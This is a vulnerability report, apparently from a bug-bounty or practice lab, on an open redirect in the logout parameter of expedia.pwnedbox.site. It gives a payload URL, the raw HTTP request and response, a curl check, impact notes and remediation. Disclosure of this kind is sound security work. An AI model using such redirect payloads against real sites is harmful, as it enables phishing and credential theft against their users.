## Title
Open Redirect - Expedia (`expedia.pwnedbox.site`)

## Description
**Affected URL:** https://expedia.pwnedbox.site/

**Affected Parameter / Field:** `logout` (GET query parameter)  

**Vulnerability Type:** Unvalidated Redirects and Forwards (Open Redirect)

An **Open Redirect** vulnerability exists in the `logout` GET parameter on **Expedia** (`https://expedia.pwnedbox.site/`). When an authenticated user clicks **Sign out**, the application navigates to `/?logout=1` to terminate the session and redirect the user.

However, rather than treating `logout` strictly as a boolean flag, the backend passes arbitrary string values supplied in the `logout` parameter directly into the `Location` HTTP response header without validation—allowing an attacker to craft a malicious logout URL (`https://expedia[.]pwnedbox.site/?logout=https://bing.com`) that logs the user out and redirects them off-site to an attacker-controlled domain.

## Steps to Reproduce
1. Log in to `https://expedia.pwnedbox.site/` and click **Sign out** in the account dropdown menu (which navigates to `https://expedia.pwnedbox.site/?logout=1`).
2. Replace the `logout` parameter value with `https://bing.com` (or navigate directly to `https://expedia[.]pwnedbox.site/?logout=https://bing.com`).
3. Observe that the server responds with `HTTP/2 302 Found` and `Location: https://bing.com`, automatically redirecting the browser to `bing.com`.

## POC (Proof of Concept)
### Payload URL for expedia.pwnedbox.site
```text
https://expedia[.]pwnedbox.site/?logout=https://bing.com
```

### HTTP Request
```http
GET /?logout=https://bing.com HTTP/2
Host: expedia[.]pwnedbox.site
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml
```

### HTTP Response
```http
HTTP/2 302 Found
Content-Type: text/html; charset=UTF-8
Location: https://bing.com
```

### cURL Verification
```bash
curl -i "https://expedia[.]pwnedbox.site/?logout=https://bing.com"
```

## Impact
An attacker can craft a malicious logout link using the trusted `https://expedia[.]pwnedbox.site/` domain and trick users into clicking it to terminate their session and redirect them seamlessly to an attacker-controlled website. Successful exploitation allows an attacker to:
* Conduct highly convincing **phishing and credential-harvesting attacks** immediately after logging the victim out (when users naturally expect to re-enter their credentials on a login page).
* Distribute malware or redirect victims to fraudulent travel booking and payment pages.
* Potentially chain the open redirect with **OAuth / SSO token theft** if third-party authentication providers rely on this logout redirect flow.

## Remediation
* **Hardcode Post-Logout Destinations:** Do not read redirect URLs from the `logout` parameter; treat `logout=1` strictly as a boolean flag and always redirect to a hardcoded internal path (such as `/` or `/login`).
* **Use Strict Allowlist Validation:** If dynamic post-logout redirects are required, validate the destination against an explicit server-side allowlist of approved internal paths on `expedia[.]pwnedbox.site`.
